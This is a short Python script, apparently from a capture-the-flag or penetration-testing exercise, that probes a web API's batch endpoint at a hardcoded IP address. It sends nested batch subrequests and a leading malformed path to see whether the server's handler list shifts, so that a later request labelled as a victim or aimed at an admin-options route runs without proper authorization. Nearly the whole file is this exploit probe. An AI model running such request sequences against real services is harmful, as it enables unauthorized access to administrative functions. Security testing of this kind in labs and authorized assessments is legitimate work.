# -*- coding: utf-8 -*-
"""Probe whether nested batch subrequests pollute / shift the outer handler list."""
import json, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
API = "/lp-json/lp/v2"
S = requests.Session()
S.headers.update({"User-Agent": "Mozilla/5.0", "Content-Type": "application/json"})

P = lambda t: API + "/ping?echo=" + t
ADM = API + "/admin/options"


def post(requests_list, label):
    r = S.post(BASE + API + "/batch", json={"requests": requests_list}, timeout=25)
    try:
        j = r.json()
    except Exception:
        print("%-34s RAW %s" % (label, " ".join(r.text.split())[:160]))
        return
    out = []
    for it in j.get("responses", []):
        b = it.get("body")
        st = it.get("status")
        if isinstance(b, dict):
            s = "svc:" + str(b.get("message"))
        elif isinstance(b, list):
            s = "list%d" % len(b)
        else:
            s = str(b)[:30]
        out.append("%s=%s" % (st, s))
    print("%-34s n=%d  %s" % (label, len(j.get("responses", [])), "  ".join(out)))


print("--- baseline")
post([{"path": P("A")}, {"path": P("B")}], "2 pings")
post([{"path": "nope"}, {"path": P("A")}, {"path": P("B")}], "bad + 2 pings")

print()
print("--- nested batch alone")
post([{"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}]}}], "batch(2 pings)")
post([{"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}, {"path": P("N3")}]}}], "batch(3 pings)")

print()
print("--- nested batch + following requests")
post([{"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}]}},
      {"path": P("AFTER1")}, {"path": P("AFTER2")}], "batch(2)+after1+after2")
post([{"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}, {"path": P("N3")}]}},
      {"path": P("AFTER1")}, {"path": P("AFTER2")}], "batch(3)+after1+after2")

print()
print("--- bad first then nested batch then victims")
post([{"path": "nope"},
      {"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}]}},
      {"path": P("VICTIM")}], "bad+batch(2)+victim")
post([{"path": "nope"},
      {"path": P("PUB")},
      {"path": ADM}], "bad+ping+ADM")
post([{"path": "nope"},
      {"path": API + "/batch", "method": "POST",
       "body": {"requests": [{"path": P("N1")}, {"path": P("N2")}]}},
      {"path": ADM}], "bad+batch(2)+ADM")
